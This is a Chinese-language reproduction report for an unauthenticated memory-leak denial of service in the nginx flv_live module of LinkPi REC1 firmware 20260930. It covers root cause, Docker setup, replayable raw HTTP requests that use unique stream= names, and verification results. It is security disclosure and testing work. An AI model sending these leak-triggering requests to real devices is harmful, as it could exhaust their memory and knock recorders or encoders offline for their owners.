# VULN-flvlive-stream-leak-dos —— LinkPi REC1 20260930 nginx `flv_live` 未认证远程内存泄漏（每条唯一 `stream=` 请求泄漏一个 `ngx_rtmp_live_stream_t`，只增不减，最终 OOM DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi REC1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）+ rtmp `application live`
- 根因：
  - `flv_live` 对每个新的 `stream=` 名向 rtmp 的 `lacf->streams[]` 插入 `ngx_rtmp_live_stream_t` 节点，但连接关闭后不回收（无删除路径）。
  - 未认证请求即可触发；名字唯一则条目线性增长，内存只增不减。
- 触发：大量未认证 `GET /flv?port=1935&app=live&stream=<唯一名>` 请求（带 Host 头，HTTP/1.1）；每条唯一 stream 使 `/stat` 的 `<stream>` 计数 +1 且连接关闭后不回退。
- 可观察现象（实测）：
  - 对照：100 次同名 stream 只产生 1 条；再次 100 次同名仍为 1 条。
  - 泄漏 A：200 个唯一名 → `<stream>` 1 → 201，立即与 0.5s 后均 201；再 200 个 → 401（线性）。
  - worker VmRSS 25012 kB → 25164 kB（+152 kB，400 个唯一名）；nginx 仍可服务（`/dashboard.php` 302）。
- 证据：`evidence/VULN-flvlive-stream-leak-dos.pcap`（6024 帧，sha256 `8bda6937d1506d5455c26b29a794d51cfa9990456e65d49957b3fc69f2d29a76`）、`poc/VULN-flvlive-stream-leak-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 请求必须命中 80 端口 `location /flv`，带 `port=1935`（匹配 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`）和 `app=live`（已配置的 application）；有 Host 头（无 Host 的 HTTP/1.0 会先触发另一条已交付的空指针崩溃 `VULN-flvlive-null-deref-dos`）。
- 名字必须是「新」的 `stream=` 值才会增长；重复名字复用已有节点。
- 每个请求泄漏量固定（一个 `ngx_rtmp_live_stream_t` 结构体 + pool 块，实测约 0.38–0.76 kB/请求）。结论是「可持续累积」而非「一次请求即崩溃」：实验台未把内存耗尽，OOM 为由此推出的影响。
- 观察通道在容器内（非公网可观测）：固件 `nginx.conf` 另有 `listen 8888` 的 `location /stat { rtmp_stat all; }`（127.0.0.1，未发布到宿主）；攻击者侧不需要该通道（触发只走 80 端口）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-rec1-20260930.zip`（234,664,722 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-rec1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`d45889c15925092a47ff4a699868a9db36fe97dee1667e53060f0948e55b1ddd`（zip 内含 `rootfs.ext4` 462,540,012 B、`record.ext4` 104,797,676 B、
    `kernel`、`u-boot.bin`、`update.bin`、`lcd.bin`、`logo.bin`、`logo.jpg`、`update.jpg`、`config` 共 11 个文件）
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c2bd15c9ab3cc5421ecfe5af7ee9b821eee0ad84670c7e097eb521bb1653840b`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`6ded357fc220def974ae5610d4739282464f1e04dfc14fa43c276501516e5a5f`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取，
    镜像内用 `COPY --chmod=000` 还原该模式）
  - `record.ext4`（Android sparse ext4，1572864 块 = 6.0 GiB 原始容量，sha256
    `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）：转换为 raw 后
    debugfs 列根目录仅有 `.` / `..`，为空的录制数据分区，未参与本镜像。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1V3 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`；`/link/shell` 也逐字节一致。
  - 全树核对（与 ENC1V3 20260930）：文件集合仅差 2 个 LED 配置
    （`/link/config/led/config.json`、`/link/config/led/dev.json` 在 ENC1V3 有、REC1 无）；
    内容不同的仅 12 个文件：`/link/config/` 下的 `hardware.json`、`netManager.json`、`config.json`、
    `group.json`、`fac` 及 `default/` 下同名 4 个文件，以及 `link/script/developer/.git/` 的 2 个索引文件
    （另有 `var/run/crond.reboot` 的 inode 模式差异，见上）。
    因此 20 条 VULN 的验证结果与 ENC1V3 一致（均 PASS）。
- **镜像**：`linkpi-rec1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **REC1 与 ENC1V3 20260930 的差异**（本轮迁移对照）：
  1. 芯片同为 SS524V100、ARM32 EABI5；rootfs 为 Android sparse ext4（与 ENC1V3 同法解包）；
  2. 仅 `/link/config/` 板级配置不同：`fac`/`model` = `REC1`（`hardware.json`）、
     `capability.eth1 = true`（ENC1V3 为 false）、`usb.lnk = 1-2`（ENC1V3 为 `1-1|1-2|3-1`）；
     `netManager.json` 里 `gw = eth1`、`ignore` 含 `eth0`、默认接口为 `eth1`
     （ENC1V3 为 `gw = eth0`、`interface.eth0`）；默认 `dns = 192.168.1.1`、`mask = 255.255.252.0`
     （ENC1V3 为 `8.8.8.8` / `255.255.255.0`）；
  3. REC1 固件包多一个空的录制数据分区 `record.ext4`；`hardware.function.record = true`（与 ENC1V3 同）；
  4. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 均逐字节一致 →
     20 条 VULN-* 根因原样存在。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_rec1_20260930 linkpi-rec1:20260930
PORT=$(docker port linkpi_rec1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-stream-leak-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-stream-leak-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| # | 请求（共 602 个，全部带 `X-Repro-Nonce`） | 说明 |
|---|---|---|
| — | `GET /flv` | 600 次 |
| — | `GET /dashboard.php` | 2 次 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（nginx 存活）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-1d6c8cdc7aeeea1c2e71d697
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b1b8ac6716f72bc103c09505e4ca9fcd; path=/
Location: /login.php
```

### 第 2 步：对照：100 次同名的 `/flv` 请求（`stream=leakctl_<tag>`）→ `<stream>` 计数只 +1

```http
GET /flv?port=1935&app=live&stream=leakctl_cd369a20 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-1d6c8cdc7aeeea1c2e71d697
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

### 第 3 步：触发：200 次唯一 stream 名（`stream=leak_<tag>_a000` …）→ `<stream>` 计数 +200 且不回落；再 200 次 `leak_<tag>_b…` 再 +200

```http
GET /flv?port=1935&app=live&stream=leak_cd369a20_a002 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-1d6c8cdc7aeeea1c2e71d697
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应体：`/flv` 进入 `ngx_rtmp_live_play` 后保持长连接，PoC 等 0.08 s 即断开；泄漏发生在服务端 `lacf->pool`（每次唯一 stream 名分配一个 `ngx_rtmp_live_stream_t`）。计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见正文与 §5）。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-stream-leak-dos.pcap`：**6024 帧**；sha256 `8bda6937d1506d5455c26b29a794d51cfa9990456e65d49957b3fc69f2d29a76`
- nonce：`RV-1d6c8cdc7aeeea1c2e71d697`（MANIFEST 同名；PCAP 原始字节出现 **602** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57664`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: GET /dashboard.php -> 302 (nginx alive): status_line='HTTP/1.1 302 Found'` |
| PASS | `control: 100 x /flv with one SAME stream name -> <stream> count +1: streams 0 -> 1 (expect 1)` |
| PASS | `control: 100 x /flv with the SAME name again -> <stream> count unchanged: streams 1 -> 1 (expect 1)` |
| PASS | `leak A: 200 x /flv with 200 unique stream names -> <stream> count +200: streams 1 -> 201 (expect 201)` |
| PASS | `leak A: entries remain after every connection is closed: streams 201 (immediately) -> 201 (0.5s later)` |
| PASS | `leak B: 200 more unique names -> <stream> count +200 again (linear): streams 201 -> 401 (expect 401)` |
| PASS | `worker VmRSS grew after 400 unique-name requests (leaked objects): rss 24940 kB -> 25156 kB (delta 216 kB)` |
| PASS | `after leak: GET /dashboard.php -> 302 (nginx still serving): status_line='HTTP/1.1 302 Found'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 在容器内把内存真正耗尽（OOM）。
- `/stat` 之外的观察面。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-stream-leak-dos.md`
